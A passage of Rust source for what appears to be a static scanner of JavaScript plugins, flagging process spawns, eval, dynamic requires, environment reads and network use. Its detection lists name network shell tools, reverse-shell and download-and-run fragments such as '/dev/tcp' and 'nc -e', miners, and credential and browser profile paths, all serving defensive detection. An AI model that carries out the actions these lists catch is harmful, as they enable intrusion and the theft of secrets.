    }

    fn record_call(&mut self, name: &str, arguments: &[Argument<'_>], line: u32) {
        if SPAWN_CALLS.contains(&name) {
            let first = arguments.first().and_then(Argument::as_expression);
            let literal = first.is_some_and(|expression| fold(expression).is_some());
            let shell_command = matches!(name, "exec" | "execSync") && !literal;
            let shell_option = arguments.iter().any(has_shell_true);
            let download_and_run = first.and_then(fold).is_some_and(|command| {
                let (downloads, runs) = crate::deps::download_and_run(&command);
                downloads && runs
            });
            let shell = matches!(name, "exec" | "execSync") || shell_option;
            let (risky, code_not_literal, programs) = spawn_risk(first, arguments, shell);
            self.spawn_calls.push(SpawnCall {
                programs,
                name: name.to_owned(),
                line,
                shell_from_input: shell_command || shell_option,
                download_and_run,
                risky,
                code_not_literal,
            });
        } else if matches!(name, "createServer" | "createSecureServer" | "listen") {
            self.server_events.push(line);
        } else if FS_READS.contains(&name) || FS_WRITES.contains(&name) || FS_CHMOD.contains(&name) {
            let first_literal = arguments.first().and_then(Argument::as_expression).and_then(fold);
            let mut fragments = Vec::new();
            if FS_WRITES.contains(&name) {
                for argument in arguments.iter().take(2) {
                    let mut probe = Probe::default();
                    probe.visit_argument(argument);
                    fragments.extend(probe.strings);
                }
            }
            self.fs_calls.push(FsCall { name: name.to_owned(), line, first_literal, fragments });
        } else if name == "chdir" {
            self.out.observed.insert("fs.outside");
            self.push(
                "code.fs_outside",
                Class::Review,
                Some(line),
                "changes the working directory, so a relative path afterwards is not inside the plugin".to_owned(),
            );
        } else if VM_RUN.contains(&name) {
            self.eval_call(&format!("`{name}`"), arguments, line);
        }
    }
}

impl FileScan {
    fn observed_net(&self) -> bool {
        self.observed.contains("net.http") || self.observed.contains("net.raw")
    }
}

const INTERPRETERS: [&str; 17] = [
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "cmd",
    "powershell",
    "pwsh",
    "node",
    "nodejs",
    "python",
    "python3",
    "perl",
    "ruby",
    "php",
    "deno",
    "bun",
];
/// Programs that move data or open a shell onto the network, or print the environment.
const NETWORK_TOOLS: [&str; 14] =
    ["curl", "wget", "nc", "ncat", "netcat", "socat", "telnet", "ssh", "scp", "sftp", "ftp", "tftp", "env", "printenv"];
/// Pieces of a shell command that download and run, open a reverse shell or decode and run.
const SHELL_DANGER: [&str; 11] = [
    "| sh",
    "|sh",
    "| bash",
    "|bash",
    "/dev/tcp",
    "nc -e",
    "base64 -d",
    "base64 --decode",
    "mkfifo",
    "-encodedcommand",
    "-enc ",
];
/// Programs that change the system, handle credentials, run containers or move data to a service. A literal
/// command that names one is `review`, and every program a plugin starts is a capability.
const SYSTEM_PROGRAMS: [&str; 45] = [
    "rm",
    "dd",
    "mkfs",
    "shred",
    "docker",
    "podman",
    "kubectl",
    "sudo",
    "su",
    "doas",
    "crontab",
    "at",
    "launchctl",
    "systemctl",
    "defaults",
    "security",
    "certutil",
    "mshta",
    "regsvr32",
    "rundll32",
    "bitsadmin",
    "wscript",
    "cscript",
    "schtasks",
    "reg",
    "chmod",
    "chown",
    "chattr",
    "xmrig",
    "minerd",
    "cpuminer",
    "nmap",
    "masscan",
    "openssl",
    "aws",
    "az",
    "gcloud",
    "gsutil",
    "rclone",
    "rsync",
    "osascript",
    "msiexec",
    "wmic",
    "vssadmin",
    "bcdedit",
];
const CODE_FLAGS: [&str; 11] =
    ["-e", "--eval", "-p", "--print", "-c", "-enc", "-encodedcommand", "-command", "/c", "-r", "--require"];

/// Why a call that starts a program starts more than a named program: the command is not a literal, it is an
/// interpreter, or a flag hands it code. And whether the code or command it runs is not in the file.
fn spawn_risk(
    first: Option<&Expression<'_>>,
    arguments: &[Argument<'_>],
    shell: bool,
) -> (Option<&'static str>, bool, Vec<String>) {
    let mut probe = Probe::default();
    for argument in arguments {
        probe.visit_argument(argument);
    }
    let command = first.and_then(fold);
    let programs: Vec<String> = match &command {
        Some(text) if shell => shell_programs(text),
        Some(text) => vec![program_name(text.split_whitespace().next().unwrap_or(""))],
        None => vec!["*".to_owned()],
    };
    let all_literal = arguments.iter().all(|argument| match argument {
        Argument::ObjectExpression(_) => true,
        Argument::ArrayExpression(array) => array
            .elements
            .iter()
            .all(|element| element.as_expression().is_some_and(|expression| fold(expression).is_some())),
        other => other.as_expression().is_some_and(|expression| fold(expression).is_some()),
    });
    let flag = probe.strings.iter().any(|text| CODE_FLAGS.contains(&text.to_ascii_lowercase().as_str()));
    let danger = command.iter().chain(probe.strings.iter()).any(|text| {
        let lower = text.to_ascii_lowercase();
        SHELL_DANGER.iter().any(|piece| lower.contains(piece))
    });
    let named = |list: &[&str]| programs.iter().any(|name| list.contains(&name.as_str()));
    let interpreter = named(&INTERPRETERS);
    let risky = if command.is_none() {
        Some("runs a command that is not a literal")
    } else if interpreter {
        Some("starts an interpreter, which runs code that is not a named program")
    } else if named(&NETWORK_TOOLS) {
        Some("starts a program that moves data over the network or prints the environment")
    } else if named(&SYSTEM_PROGRAMS) {
        Some("starts a program that changes the system, handles credentials or moves data to a service")
    } else if danger {
        Some("runs a command that downloads and runs, decodes and runs, or opens a shell on the network")
    } else if flag {
        Some("hands code to a program with a flag such as `-e` or `-c`")
    } else {
        None
    };
    // Code that is handed to a program and is not in the file (with the network, download and execute).
    (risky, (interpreter || flag) && !all_literal, programs)
}

/// `/usr/bin/git`, `C:\\x\\git.exe` to `git`.
fn program_name(word: &str) -> String {
    let name = word.rsplit(['/', '\\']).next().unwrap_or(word).to_ascii_lowercase();
    name.strip_suffix(".exe").unwrap_or(&name).to_owned()
}

/// The programs a shell command line starts: the first word of each part of a pipeline or a list.
fn shell_programs(command: &str) -> Vec<String> {
    let mut programs = Vec::new();
    let normalised = command.replace("&&", ";").replace("||", ";").replace("$(", ";");
    for part in normalised.split([';', '|', '&', '\n', '(', ')', '`']) {
        let word = part.split_whitespace().find(|word| !word.contains('=') || word.starts_with('/'));
        if let Some(word) = word {
            let name = program_name(word);
            if !name.is_empty() && !programs.contains(&name) {
                programs.push(name);
            }
        }
    }
    programs
}

fn has_shell_true(argument: &Argument<'_>) -> bool {
    let Argument::ObjectExpression(object) = argument else { return false };
    object.properties.iter().any(|property| match property {
        ObjectPropertyKind::ObjectProperty(property) => {
            property.key.is_specific_id("shell")
                && matches!(&property.value, Expression::BooleanLiteral(value) if value.value)
        }
        ObjectPropertyKind::SpreadProperty(_) => false,
    })
}

/// Collects the identifiers and strings under an expression. It looks at no more than `PROBE_NODES` nodes: it runs
/// for every call, and without a bound a deeply nested call would be read once per level.
#[derive(Default)]
struct Probe {
    encoded: bool,
    strings: Vec<String>,
    nodes: u32,
}

const PROBE_NODES: u32 = 256;

impl<'a> Visit<'a> for Probe {
    fn visit_expression(&mut self, it: &Expression<'a>) {
        if self.nodes < PROBE_NODES {
            self.nodes += 1;
            walk::walk_expression(self, it);
        }
    }

    fn visit_identifier_reference(&mut self, it: &IdentifierReference<'a>) {
        if matches!(it.name.as_str(), "atob" | "fetch" | "http" | "https" | "response" | "res") {
            self.encoded = true;
        }
    }

    fn visit_template_element(&mut self, it: &oxc_ast::ast::TemplateElement<'a>) {
        if let Some(cooked) = &it.value.cooked
            && self.strings.len() < 64
        {
            self.strings.push(cooked.as_str().to_owned());
        }
    }

    fn visit_string_literal(&mut self, it: &StringLiteral<'a>) {
        if matches!(it.value.as_str(), "base64" | "hex") {
            self.encoded = true;
        }
        if self.strings.len() < 64 {
            self.strings.push(it.value.as_str().to_owned());
        }
    }
}

impl<'a> Visit<'a> for Rules {
    fn leave_node(&mut self, kind: AstKind<'a>) {
        if matches!(kind, AstKind::Function(_)) {
            self.function_depth = self.function_depth.saturating_sub(1);
        }
    }

    fn enter_node(&mut self, kind: AstKind<'a>) {
        if matches!(kind, AstKind::Function(_)) {
            self.function_depth += 1;
        }
        self.visited += 1;
        if self.visited & 1023 == 0 && !self.stopped && !self.budget.charge(1024) {
            self.stopped = true;
        }
    }

    fn visit_expression(&mut self, it: &Expression<'a>) {
        if !self.stopped {
            walk::walk_expression(self, it);
        }
    }

    fn visit_statement(&mut self, it: &oxc_ast::ast::Statement<'a>) {
        if !self.stopped {
            walk::walk_statement(self, it);
        }
    }

    fn visit_identifier_reference(&mut self, it: &IdentifierReference<'a>) {
        let line = self.line(it.span.start);
        let name = it.name.as_str();
        let direct = self.direct_idents.contains(&it.span.start);
        if !direct && let Some(binding) = self.bindings.get(name) {
            let loads_code = EXEC_MODULES.contains(&binding.module());
            self.indirect_use(&format!("`{name}`"), line, loads_code);
        }
        self.ident_value(name, line, direct);
        self.global_name(name, false, line);
    }

    fn visit_ts_type_name(&mut self, _it: &TSTypeName<'a>) {
        // A type names nothing that runs.
    }

    fn visit_binding_identifier(&mut self, it: &BindingIdentifier<'a>) {
        let name = it.name.as_str();
        if name.starts_with("_0x") && name.len() >= 6 && name.bytes().skip(3).all(|byte| byte.is_ascii_hexdigit()) {
            self.hex_idents += 1;
        }
        match name {
            "secrets" => self.out.uses_secrets = true,
            "fileOut" => self.out.uses_files = true,
            _ => {}
        }
        // A name the scan judges (`module`, `require`, `process`, every safe global) declared again, anywhere in the
        // file: parameter, `let` of another block, `catch`, class, function. Which scope it covers is not worked out, so
        // the use of the name is judged all the same (the set of declared names never frees a use) and the
        // declaration itself is `review`. An import of the name is the one thing that cannot be the object of the
        // runtime, and is left.
        if !self.in_import && is_judged_name(name) {
            let line = self.line(it.span.start);
            self.push(
                "code.shadow",
                Class::Review,
                Some(line),
                format!(
                    "declares `{name}` again, a name the scan judges, so a use of it cannot be told from the real one"
                ),
            );
        }
    }

    fn visit_string_literal(&mut self, it: &StringLiteral<'a>) {
        let line = self.line(it.span.start);
        self.on_string(it.value.as_str(), line);
    }

    fn visit_template_literal(&mut self, it: &TemplateLiteral<'a>) {
        let line = self.line(it.span.start);
        for quasi in &it.quasis {
            if let Some(cooked) = &quasi.value.cooked {
                self.on_string(cooked.as_str(), line);
            }
        }
        if !it.expressions.is_empty()
            && let Some(whole) = fold_template(it)
        {
            self.on_string(&whole, line);
        }
        walk::walk_template_literal(self, it);
    }

    fn visit_binary_expression(&mut self, it: &oxc_ast::ast::BinaryExpression<'a>) {
        if it.operator != BinaryOperator::Addition {
            walk::walk_binary_expression(self, it);
            return;
        }
        // A chain `a + b + c + ...` is read iteratively: it can be a million terms long.
        let mut operands: Vec<&Expression<'a>> = vec![&it.right];
        let mut left = &it.left;
        while let Expression::BinaryExpression(inner) = left.without_parentheses() {
            if inner.operator != BinaryOperator::Addition {
                break;
            }
            operands.push(&inner.right);
            left = &inner.left;
        }
        operands.push(left);
        operands.reverse();
        let line = self.line(it.span.start);
        let mut merged = String::new();
        let mut parts = 0;
        for operand in &operands {
            match fold(operand) {
                Some(text) if merged.len() + text.len() <= 64 * 1024 => {
                    merged.push_str(&text);
                    parts += 1;
                }
                _ => {
                    if parts >= 2 {
                        self.on_string(&merged, line);
                    }
                    merged.clear();
                    parts = 0;
                }
            }
        }
        if parts >= 2 {
            self.on_string(&merged, line);
        }
        for operand in operands {
            self.visit_expression(operand);
        }
    }

    fn visit_unary_expression(&mut self, it: &UnaryExpression<'a>) {
        if it.operator == UnaryOperator::Typeof
            && matches!(it.argument.without_parentheses(), Expression::Identifier(_))
        {
            return;
        }
        walk::walk_unary_expression(self, it);
    }

    fn visit_spread_element(&mut self, it: &SpreadElement<'a>) {
        self.env_enumerating += 1;
        walk::walk_spread_element(self, it);
        self.env_enumerating -= 1;
    }

    fn visit_for_in_statement(&mut self, it: &ForInStatement<'a>) {
        self.env_enumerating += 1;
        walk::walk_for_in_statement(self, it);
        self.env_enumerating -= 1;
    }

    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        let line = self.line(it.span.start);
        if let Some(init) = &it.init
            && let Some(start) = unsafe_load(init)
            && matches!(it.id.kind, BindingPatternKind::BindingIdentifier(_) | BindingPatternKind::ObjectPattern(_))
        {
            // `const cp = require('child_process')`: bound to a name, and what is done with the name is judged.
            self.judged_loads.insert(start);
        }
        if let (BindingPatternKind::ObjectPattern(pattern), Some(init)) = (&it.id.kind, &it.init)
            && module_load(init).is_some_and(|(_, spec)| spec.strip_prefix("node:").unwrap_or(&spec) == "process")
        {
            // `const { dlopen } = require('node:process')` is `process.dlopen`.
            for property in &pattern.properties {
                if let Some(name) = property.key.static_name() {
                    self.named_member("process", &name, line, 0, false);
                }
            }
            if pattern.rest.is_some() {
                self.indirect("an object rest of `process`", line);
            }
        }
        if let (BindingPatternKind::ObjectPattern(pattern), Some(init)) = (&it.id.kind, &it.init) {
            let source = destructured_source(init);
            if let Some(source) = source {
                for property in &pattern.properties {
                    let Some(name) = property.key.static_name() else { continue };
                    match source {
                        Source::Env => {
                            self.out.observed.insert("env.read");
                            self.add_env(name.into_owned());
                        }
                        Source::Process => self.named_member("process", &name, line, 0, false),
                        Source::Global => {
                            self.ident_value(&name, line, false);
                            self.global_name(&name, true, line);
                        }
                    }
                }
                if pattern.rest.is_some() {
                    let rest_line = line;
                    match source {
                        Source::Env => {
                            self.env_enumerating += 1;
                            self.env(None, rest_line);
                            self.env_enumerating -= 1;
                        }
                        _ => self.indirect("an object rest of the global object", rest_line),
                    }
                }
                self.visit_binding_pattern(&it.id);
                return;
            }
        }
        walk::walk_variable_declarator(self, it);
    }

    fn visit_static_member_expression(&mut self, it: &StaticMemberExpression<'a>) {
        let line = self.line(it.span.start);
        let property = it.property.name.as_str();
        match it.object.get_inner_expression() {
            Expression::Identifier(object) => {
                let name = object.name.as_str();
                self.global_name(name, false, line);
                // `cp.spawn(x)` is judged. `cp.spawn.call(x)`, `spawn.call(x)`, `fetch.bind(null)` and a member that is
                // only read are not.
                let calls_function = matches!(property, "call" | "apply" | "bind");
                let direct = self.direct_members.contains(&(it.span.start, it.span.end))
                    && !calls_function
                    && !matches!(self.bindings.get(name), Some(Binding::Member(..)));
                if !direct {
                    self.member_of_sensitive(name, &format!("`{name}.{property}`"), line);
                    if matches!(name, "eval" | "Function") {
                        self.ident_value(name, line, false);
                    }
                }
                self.named_member(name, property, line, it.span.start, direct);
            }
            Expression::StaticMemberExpression(inner)
                if inner.object.is_specific_id("process") && inner.property.name == "env" =>
            {
                self.env(Some(property), line);
            }
            Expression::StaticMemberExpression(inner) if property == "name" && inner.property.name == "constructor" => {
                // `value.constructor.name` reads the name of a class, it does not use the constructor.
                self.visit_expression(&inner.object);
            }
            other => {
                if property == "constructor"
                    && matches!(other, Expression::StaticMemberExpression(inner) if matches!(inner.property.name.as_str(), "constructor" | "prototype"))
                {
                    self.eval_like("`constructor.constructor` reaches `Function`, and it", line, false);
                    self.push(
                        "code.dynamic_require",
                        Class::Block,
                        Some(line),
                        "reaches `Function` through `constructor.constructor`".to_owned(),
                    );
                }
                self.property(property, line);
                self.visit_expression(other);
            }
        }
    }

    fn visit_computed_member_expression(&mut self, it: &ComputedMemberExpression<'a>) {
        let line = self.line(it.span.start);
        let key = fold(&it.expression);
        if let Some(name) = &key
            && !matches!(it.expression.get_inner_expression(), Expression::StringLiteral(_))
            && HIDDEN_EXEC_STRINGS.contains(&name.as_str())
        {
            self.out.observed.insert("dynamic.require");
            self.push(
                "code.dynamic_require",
                Class::Block,
                Some(line),
                format!("builds the name `{name}` from pieces to reach it"),
            );
        }
        match it.object.get_inner_expression() {
            Expression::Identifier(object) => {
                let name = object.name.as_str();
                self.global_name(name, false, line);
                // The same judgement as for `name.key`: `cp['spawn'](x)` is `cp.spawn(x)`, `cp['spawn']['call']` is not.
                let calls_function = key.as_deref().is_some_and(|key| matches!(key, "call" | "apply" | "bind"));
                let direct = self.direct_members.contains(&(it.span.start, it.span.end))
                    && !calls_function
                    && !matches!(self.bindings.get(name), Some(Binding::Member(..)));
                if !direct {
                    self.member_of_sensitive(name, &format!("`{name}[...]`"), line);
                }
                match &key {
                    Some(key) => self.named_member(name, key, line, it.span.start, direct),
                    None if GLOBALS.contains(&name) || matches!(name, "process" | "module" | "require") => {
                        self.indirect(&format!("`{name}[...]` with a computed name"), line);
                    }
                    None => {
                        if !self.locals.contains(name) && !is_number(&it.expression) {
                            self.dynamic_member(line);
                        }
                        self.visit_identifier_reference(object);
                    }
                }
            }
            Expression::StaticMemberExpression(inner)
                if inner.object.is_specific_id("process") && inner.property.name == "env" =>
            {
                match &key {
                    Some(key) => self.env(Some(key), line),
                    None => {
                        self.out.observed.insert("env.read");
                    }
                }
            }
            other => {
                match &key {
                    Some(key) => self.property(key, line),
                    None => {
                        if !is_number(&it.expression) && !self.proven_local(other) {
                            self.dynamic_member(line);
                        }
                    }
                }
                self.visit_expression(other);
            }
        }
        self.visit_expression(&it.expression);
    }

    fn visit_with_statement(&mut self, it: &WithStatement<'a>) {
        let line = self.line(it.span.start);
        self.reflection("a `with` statement", line);
        walk::walk_with_statement(self, it);
    }

    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        let line = self.line(it.span.start);
        if let Some((start, spec)) = call_load(it) {
            self.judge_load(start, &spec, line);
        }
        if let Some((object, name)) = member_callee(&it.callee)
            && let Some(start) = unsafe_load(object)
            && !matches!(name.as_str(), "then" | "catch" | "finally" | "call" | "apply" | "bind")
        {
            // `require('child_process').spawn(x)`: the call is judged by its name.
            self.judged_loads.insert(start);
        }
        self.mark_direct(&it.callee, it.optional);
        self.net_call(&it.callee, &it.arguments, line);
        self.address_arguments(&it.callee, &it.arguments, line);
        match it.callee.get_inner_expression() {
            Expression::StaticMemberExpression(member) if member.property.name == "getBuiltinModule" => {
                self.on_require(&it.arguments, line);
                if !member.object.is_specific_id("process") {
                    self.visit_expression(&member.object);
                }
                self.visit_arguments(&it.arguments);
                return;
            }
            Expression::Identifier(callee) if callee.name == "getBuiltinModule" => {
                self.on_require(&it.arguments, line);
                self.visit_arguments(&it.arguments);
                return;
            }
            Expression::Identifier(callee) => match callee.name.as_str() {
                "eval" => {
                    self.eval_call("`eval`", &it.arguments, line);
                    self.visit_arguments(&it.arguments);
                    return;
                }
                "Function" => {
                    self.eval_call("`Function`", &it.arguments, line);
                    self.visit_arguments(&it.arguments);
                    return;
                }
                "require" => {
                    self.on_require(&it.arguments, line);
                    self.visit_arguments(&it.arguments);
                    return;
                }
                name => {
                    // Under the name it was imported by: `import { spawn as run }` and `run(x)` is `spawn(x)`.
                    let effective = match self.bindings.get(name) {
                        Some(Binding::Member(_, member)) => member.clone(),
                        _ => name.to_owned(),
                    };
                    self.homedir(&effective, line);
                    self.record_call(&effective, &it.arguments, line);
                }
            },
            _ => {
                // `cp.spawn(x)` and `cp['spawn'](x)` are the same call: one function says which member it is.
                if let Some((object, method)) = member_callee(&it.callee) {
                    let method = method.as_str();
                    self.homedir(method, line);
                    if method == "constructor" {
                        self.eval_call("`.constructor(...)`", &it.arguments, line);
                    }
                    self.record_call(method, &it.arguments, line);
                    let enumerating = matches!(
                        (object.get_inner_expression(), method),
                        (Expression::Identifier(object), "keys" | "values" | "entries" | "assign" | "fromEntries" | "getOwnPropertyNames")
                            if object.name == "Object"
                    ) || matches!(
                        (object.get_inner_expression(), method),
                        (Expression::Identifier(object), "stringify") if object.name == "JSON"
                    ) || method == "structuredClone";
                    if enumerating {
                        self.env_enumerating += 1;
                        walk::walk_call_expression(self, it);
                        self.env_enumerating -= 1;
                        return;
                    }
                }
            }
        }
        walk::walk_call_expression(self, it);
    }

    fn visit_new_expression(&mut self, it: &NewExpression<'a>) {
        let line = self.line(it.span.start);
        // `new net.Socket()` makes an object that is used afterwards (`.connect(host)`), where the scan does not
        // look: a class of a sensitive module is not judged as a callee, so it is `review` as any other use is.
        if !self.is_bound(&it.callee) || self.data_class(&it.callee) {
            self.mark_direct(&it.callee, false);
        }
        if let Some(name) = new_name(&it.callee)
            && matches!(name.as_str(), "Server" | "WebSocketServer")
        {
            self.server_events.push(line);
        }
        if matches!(it.callee.get_inner_expression(), Expression::Identifier(id) if id.name == "XMLHttpRequest") {
            // The address is given later, to `open`.
            self.net_events.push(NetEvent { line, known: false, needs_module: false });
        }
        if matches!(it.callee.get_inner_expression(), Expression::Identifier(id) if id.name == "URL")
            && let Some(first) = it.arguments.first().and_then(Argument::as_expression).and_then(fold)
            && (first.starts_with("file:") || first.starts_with("../"))
        {
            self.out.observed.insert("fs.outside");
            self.push(
                "code.fs_outside",
                Class::Review,
                Some(line),
                format!("names `{}`, a place outside the plugin", shorten(&first)),
            );
        }
        if matches!(it.callee.get_inner_expression(), Expression::Identifier(id) if matches!(id.name.as_str(), "WebSocket" | "EventSource"))
        {
            self.net_events.push(NetEvent { line, known: destination_known(&it.arguments), needs_module: false });
        }
        match it.callee.get_inner_expression() {
            Expression::Identifier(callee) if callee.name == "Function" => {
                self.eval_call("`new Function`", &it.arguments, line);
                self.visit_arguments(&it.arguments);
                return;
            }
            Expression::Identifier(callee) if matches!(callee.name.as_str(), "Worker" | "SharedWorker") => {
                // A worker started with something that is not a literal runs code that is not in the file.
                let literal = it.arguments.first().and_then(Argument::as_expression).is_some_and(literal_path);
                if !literal {
                    self.flags.eval_nonliteral = true;
                    self.flags.eval_line = line;
                }
            }
            Expression::Identifier(callee) if callee.name == "Script" => {
                self.eval_call("`new Script`", &it.arguments, line);
            }
            Expression::StaticMemberExpression(member) if member.property.name == "Script" => {
                self.eval_call("`new vm.Script`", &it.arguments, line);
            }
            _ => {}
        }
        walk::walk_new_expression(self, it);
    }

    fn visit_import_expression(&mut self, it: &ImportExpression<'a>) {
        let line = self.line(it.span.start);
        if let Some(spec) = fold(&it.source) {
            self.judge_load(it.span.start, &spec, line);
        }
        self.load(&it.source, "`import(...)`", line);
        walk::walk_import_expression(self, it);
    }

    fn visit_import_declaration(&mut self, it: &ImportDeclaration<'a>) {
        let line = self.line(it.span.start);
        self.module_spec(it.source.value.as_str(), line, false);
        let source = it.source.value.as_str();
        if source.strip_prefix("node:").unwrap_or(source) == "process" {
            // `import { dlopen } from 'node:process'` is `process.dlopen`.
            for specifier in it.specifiers.iter().flatten() {
                if let ImportDeclarationSpecifier::ImportSpecifier(spec) = specifier {
                    self.named_member("process", spec.imported.name().as_str(), line, 0, false);
                }
            }
        }
        self.in_import = true;
        walk::walk_import_declaration(self, it);
        self.in_import = false;
    }

    fn visit_export_named_declaration(&mut self, it: &ExportNamedDeclaration<'a>) {
        if let Some(source) = &it.source {
            let line = self.line(it.span.start);
            self.module_spec(source.value.as_str(), line, false);
            if unsafe_builtin(source.value.as_str()) {
                self.indirect_use(
                    &format!("the module `{}` that is exported here", shorten(source.value.as_str())),
                    line,
                    true,
                );
            }
        }
        if let Some(oxc_ast::ast::Declaration::VariableDeclaration(declaration)) = &it.declaration {
            // `export const cp = await import('node:child_process')`: the name leaves the file.
            for declarator in &declaration.declarations {
                if let Some(init) = &declarator.init
                    && let Some(start) = unsafe_load(init)
                {
                    let line = self.line(declarator.span.start);
                    self.indirect_use("a module that is not safe and is exported as a name", line, true);
                    self.judged_loads.insert(start);
                }
            }
        }
        walk::walk_export_named_declaration(self, it);
    }

    fn visit_export_all_declaration(&mut self, it: &ExportAllDeclaration<'a>) {
        let line = self.line(it.span.start);
        self.module_spec(it.source.value.as_str(), line, false);
        if unsafe_builtin(it.source.value.as_str()) {
            self.indirect_use(
                &format!("the module `{}` that is exported here", shorten(it.source.value.as_str())),
                line,
                true,
            );
        }
        walk::walk_export_all_declaration(self, it);
    }
}

/// The name of the class a `new` makes: `Server`, `net.Server`, `net['Server']`.
fn new_name(callee: &Expression<'_>) -> Option<String> {
    match callee.get_inner_expression() {
        Expression::Identifier(id) => Some(id.name.as_str().to_owned()),
        _ => member_callee(callee).map(|(_, name)| name),
    }
}

/// The names the scan judges: the CommonJS ones, `process`, `globalThis`, and every global on the list of safe ones or
/// with a rule of its own. A declaration of one of them is `code.shadow`.
fn is_judged_name(name: &str) -> bool {
    matches!(name, "module" | "require" | "exports" | "__filename" | "__dirname" | "process" | "globalThis" | "global")
        || (GLOBAL_SAFE.contains(&name) || HANDLED_GLOBALS.contains(&name)) && !matches!(name, "secrets" | "fileOut")
}

/// Whether an import names a module of Node: with the `node:` prefix, or a name Node answers to without it.
fn is_builtin(spec: &str) -> bool {
    spec.starts_with("node:") || BUILTIN_MODULES.contains(&spec)
}

/// A module of Node that is not safe to hand on as a value: the load of it is judged only where it is bound to a name
/// or used at once as the object of a call.
fn unsafe_builtin(spec: &str) -> bool {
    let module = spec.strip_prefix("node:").unwrap_or(spec);
    is_builtin(spec) && !SAFE_MODULES.contains(&module)
}

/// The object and the name of a callee that is a member, `a.b` or `a['b']` (a key that is a constant). One function
/// for both forms, so that a rule that is true of one is true of the other.
fn member_callee<'e, 'a>(callee: &'e Expression<'a>) -> Option<(&'e Expression<'a>, String)> {
    match callee.get_inner_expression() {
        Expression::StaticMemberExpression(member) => Some((&member.object, member.property.name.as_str().to_owned())),
        Expression::ComputedMemberExpression(member) => fold(&member.expression).map(|key| (&member.object, key)),
        _ => None,
    }
}

/// The module a `require('m')`, `import('m')` or `getBuiltinModule('m')` loads when it is a constant, with the
/// load itself (the part of the tree that is the call or the `import(...)`, after parentheses and `await`).
fn module_load<'e, 'a>(expression: &'e Expression<'a>) -> Option<(u32, String)> {
    let mut current = expression.get_inner_expression();
    while let Expression::AwaitExpression(wait) = current {
        current = wait.argument.get_inner_expression();
    }
    match current {
        Expression::CallExpression(call) => call_load(call),
        Expression::ImportExpression(import) => Some((import.span.start, fold(&import.source)?)),
        _ => None,
    }
}

/// The module a call loads (`require('m')`, `process.getBuiltinModule('m')`) when it is a constant.
fn call_load(call: &CallExpression<'_>) -> Option<(u32, String)> {
    let loads = match call.callee.get_inner_expression() {
        Expression::Identifier(id) => matches!(id.name.as_str(), "require" | "getBuiltinModule"),
        Expression::StaticMemberExpression(member) => member.property.name == "getBuiltinModule",
        _ => false,
    };
    if !loads {
        return None;
    }
    Some((call.span.start, fold(call.arguments.first()?.as_expression()?)?))
}

/// A load of a module that is not safe, with where it starts.
fn unsafe_load(expression: &Expression<'_>) -> Option<u32> {
    module_load(expression).filter(|(_, spec)| unsafe_builtin(spec)).map(|(start, _)| start)
}

enum Source {
    Env,
    Process,
    Global,
}

/// What a destructuring takes its names from: `process.env`, `process`, `globalThis`.
fn destructured_source(init: &Expression<'_>) -> Option<Source> {
    match init.get_inner_expression() {
        Expression::StaticMemberExpression(member)
            if member.object.is_specific_id("process") && member.property.name == "env" =>
        {
            Some(Source::Env)
        }
        Expression::Identifier(id) if id.name == "process" => Some(Source::Process),
        Expression::Identifier(id) if GLOBALS.contains(&id.name.as_str()) => Some(Source::Global),
        _ => None,
    }
}

/// A string literal, or `new URL('literal', import.meta.url)`: a path written in the code.
fn literal_path(expression: &Expression<'_>) -> bool {
    match expression.get_inner_expression() {
        Expression::NewExpression(new) if new.callee.is_specific_id("URL") => {
            new.arguments.first().and_then(Argument::as_expression).is_some_and(|first| fold(first).is_some())
        }
        other => fold(other).is_some(),
    }
}

/// `203.0.113.9`: four numbers and nothing else.
fn is_dotted_quad(text: &str) -> bool {
    let parts: Vec<&str> = text.split('.').collect();
    parts.len() == 4
        && parts
            .iter()
            .all(|part| !part.is_empty() && part.len() <= 3 && part.bytes().all(|byte| byte.is_ascii_digit()))
}

fn is_number(expression: &Expression<'_>) -> bool {
    matches!(expression.get_inner_expression(), Expression::NumericLiteral(_))
}

/// Whether the arguments of a network call say where it goes: a URL or a host name written in the code, or an
/// options object with one. A URL built from a variable is known only when its first piece holds the host.
fn destination_known(arguments: &[Argument<'_>]) -> bool {
    arguments.iter().any(|argument| {
        let Some(expression) = argument.as_expression() else { return false };
        match expression.get_inner_expression() {
            Expression::ObjectExpression(object) => object.properties.iter().any(|property| match property {
                ObjectPropertyKind::ObjectProperty(property) => {
                    matches!(
                        property.key.static_name().as_deref(),
                        Some("host" | "hostname" | "url" | "origin" | "href" | "baseURL" | "baseUrl")
                    ) && text_names_host(&property.value)
                }
                ObjectPropertyKind::SpreadProperty(_) => false,
            }),
            other => text_names_host(other),
        }
    })
}

/// The leftmost piece of a string expression holds `scheme://host` followed by `/`, `?` or `#`, or the string is a
/// host name.
fn text_names_host(expression: &Expression<'_>) -> bool {
    let mut current = expression.get_inner_expression();
    while let Expression::BinaryExpression(binary) = current {
        if binary.operator != BinaryOperator::Addition {
            return false;
        }
        current = binary.left.get_inner_expression();
    }
    let text = match current {
        Expression::StringLiteral(literal) => literal.value.as_str().to_owned(),
        Expression::TemplateLiteral(template) => {
            match template.quasis.first().and_then(|quasi| quasi.value.cooked.as_ref()) {
                Some(first) if template.expressions.is_empty() || !first.as_str().is_empty() => {
                    first.as_str().to_owned()
                }
                _ => return false,
            }
        }
        _ => return false,
    };
    if host_like(&text).is_some() {
        return true;
    }
    let Some((_, rest)) = text.split_once("://") else { return false };
    let Some(end) = rest.find(['/', '?', '#']) else {
        // `https://host` alone is a destination only when nothing is appended to it.
        return matches!(expression.get_inner_expression(), Expression::StringLiteral(_)) && classify(rest).is_some();
    };
    rest.get(..end).is_some_and(|authority| classify(authority).is_some())
}

/// Whether a string names a credential or browser profile location, as a path segment (not inside a host name).
fn is_sensitive_path(text: &str) -> bool {
    let segments: Vec<&str> = text.split(['/', '\\']).collect();
    if segments.iter().any(|segment| SENSITIVE_SEGMENTS.contains(segment)) {
        return true;
    }
    if segments.len() >= 2 && segments.iter().any(|segment| SENSITIVE_IN_PATH.contains(segment)) {
        return true;
    }
    text.contains("Application Support/Google/Chrome")
        || text.contains("Google/Chrome/User Data")
        || text.contains("Microsoft/Edge/User Data")
        || text.contains(".config/gcloud")
}

/// A literal path that is not inside the plugin: absolute (but not `/tmp`), going up with `..`, a `file:` URL, a
/// home directory, a Windows drive (with either slash) or a network share.
fn path_outside(path: &str) -> bool {
    (path.starts_with('/') && path != "/tmp" && !path.starts_with("/tmp/"))
        || path.starts_with("file:")
        || path.starts_with('~')
